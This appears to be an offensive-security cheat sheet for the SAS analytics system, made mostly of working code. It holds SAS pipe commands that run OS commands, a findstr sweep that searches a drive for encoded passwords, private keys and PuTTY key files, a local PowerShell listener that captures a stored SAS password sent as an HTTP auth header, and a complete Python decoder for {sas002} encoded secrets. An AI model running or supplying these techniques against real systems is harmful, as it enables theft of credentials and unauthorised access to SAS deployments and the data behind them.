# Description
The code is given in [SAS language](https://en.wikipedia.org/wiki/SAS_language) for the SAS system.

# Find credentials on Windows
```sas
/* https://documentation.sas.com/doc/en/pgmsascdc/9.4_3.5/proc/p18zxcefav5k25n11ano9p2b71er.htm#n0rhf48ontv9nzn10ncxiwpshei8 */
/*
/c:"{sas00"
/c:"pwencode"
/c:"PWD"
/c:"password"
/c:"PuTTY-User-Key-File"
/c:"PRIVATE KEY-----"
*/
filename cmd pipe 'cd /d "E:\" && (for /r %f in (*) do @findstr /p /i /n /c:"{sas00" "%f" >nul && (echo %f && findstr /p /i /n /c:"{sas00" "%f"))';

data _null_;
	infile cmd;
	input;
	put _infile_;
run;
```

# Run system commands
```sas
/* run system commands*/
filename cmd pipe 'dir';

data _null_;
	infile cmd;
	input;
	put _infile_;
run;
```

# Decrypt an encrypted password on remote Windows
```sas
/*
Ref:
 - https://dmitriy-alergant.medium.com/a-simple-way-to-decode-any-sas-pwencoded-passwords-49221ca8765
 - http://harchut.de/proof-of-concept/sas-pwencode-decode/sas-pwencode-decode.html

$http = [System.Net.HttpListener]::new() 
$http.Prefixes.Add("http://localhost:10080/")
$http.Start()
$context = $http.GetContext()
write-host $context.Request.Headers.GetValues("Authorization")
$buffer = [System.Text.Encoding]::UTF8.GetBytes($context.Request.Headers.GetValues("Authorization"))
$context.Response.ContentLength64 = $buffer.Length
$context.Response.OutputStream.Write($buffer, 0, $buffer.Length)
$context.Response.OutputStream.Close()
*/

/* start a local http server*/
filename cmd pipe 'start powershell -Command "$http = [System.Net.HttpListener]::new(); $http.Prefixes.Add(\"http://localhost:10080/\"); $http.Start(); $context = $http.GetContext(); write-host $context.Request.Headers.GetValues(\"Authorization\"); $buffer = [System.Text.Encoding]::UTF8.GetBytes($context.Request.Headers.GetValues(\"Authorization\"));$context.Response.ContentLength64 = $buffer.Length; $context.Response.OutputStream.Write($buffer, 0, $buffer.Length); $context.Response.OutputStream.Close()"';

filename out TEMP;
proc http
    webusername="sasadm@saspw"
    webpassword="{sas..."
    auth_basic
    method="GET"
    url="http://localhost:10080"
    out=out;
run;

data _null_;
    infile out;
    input;
    put _INFILE_;
run;
```

# Decode an {sas002} secret
```python
#!/usr/bin/env python3
"""Decode SAS PWENCODE {sas002} values without SAS or Java.
Usage: python3 sas002_decode.py [ENCODED_VALUE]
If the value is omitted, it is read from an interactive prompt.
"""
import argparse
import getpass
import re

_MODULUS = 0x5CD8EE25
_DECRYPT_EXPONENT = 3
_PATTERN = re.compile(r"\{(?:sas002|sasenc)\}([0-9a-f]+)", re.IGNORECASE)

def decode_sas002(value: str) -> str:
    """Return the UTF-8 plaintext in a SAS002-encoded password."""
    match = _PATTERN.fullmatch(value.strip())
    if match is None:
        raise ValueError("expected a {sas002} value followed by hexadecimal data")

    payload = match.group(1)
    if len(payload) % 8 != 0 or len(payload) < 16:
        raise ValueError("invalid SAS002 data length")
    data = bytes.fromhex(payload)

    # The first block stores the plaintext byte count in its low 16 bits.
    header = pow(int.from_bytes(data[:4], "little"), _DECRYPT_EXPONENT, _MODULUS)
    byte_count = header & 0xFFFF
    blocks_needed = (byte_count + 2) // 3
    if byte_count == 0 or len(data) != 4 + 4 * blocks_needed:
        raise ValueError("SAS002 length header does not match the data")

    plaintext = bytearray()
    for offset in range(4, len(data), 4):
        block = int.from_bytes(data[offset : offset + 4], "big")
        decoded = pow(block, _DECRYPT_EXPONENT, _MODULUS)
        plaintext.extend(decoded.to_bytes(4, "big")[1:])

    return plaintext[:byte_count].decode("utf-8")

def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("encoded", nargs="?", help="SAS002 value; prompts if omitted")
    args = parser.parse_args()
    value = args.encoded if args.encoded is not None else getpass.getpass("SAS002 value: ")
    try:
        print(decode_sas002(value))
    except (ValueError, UnicodeDecodeError) as exc:
        parser.exit(1, f"Error: {exc}\n")

if __name__ == "__main__":
    main()
```
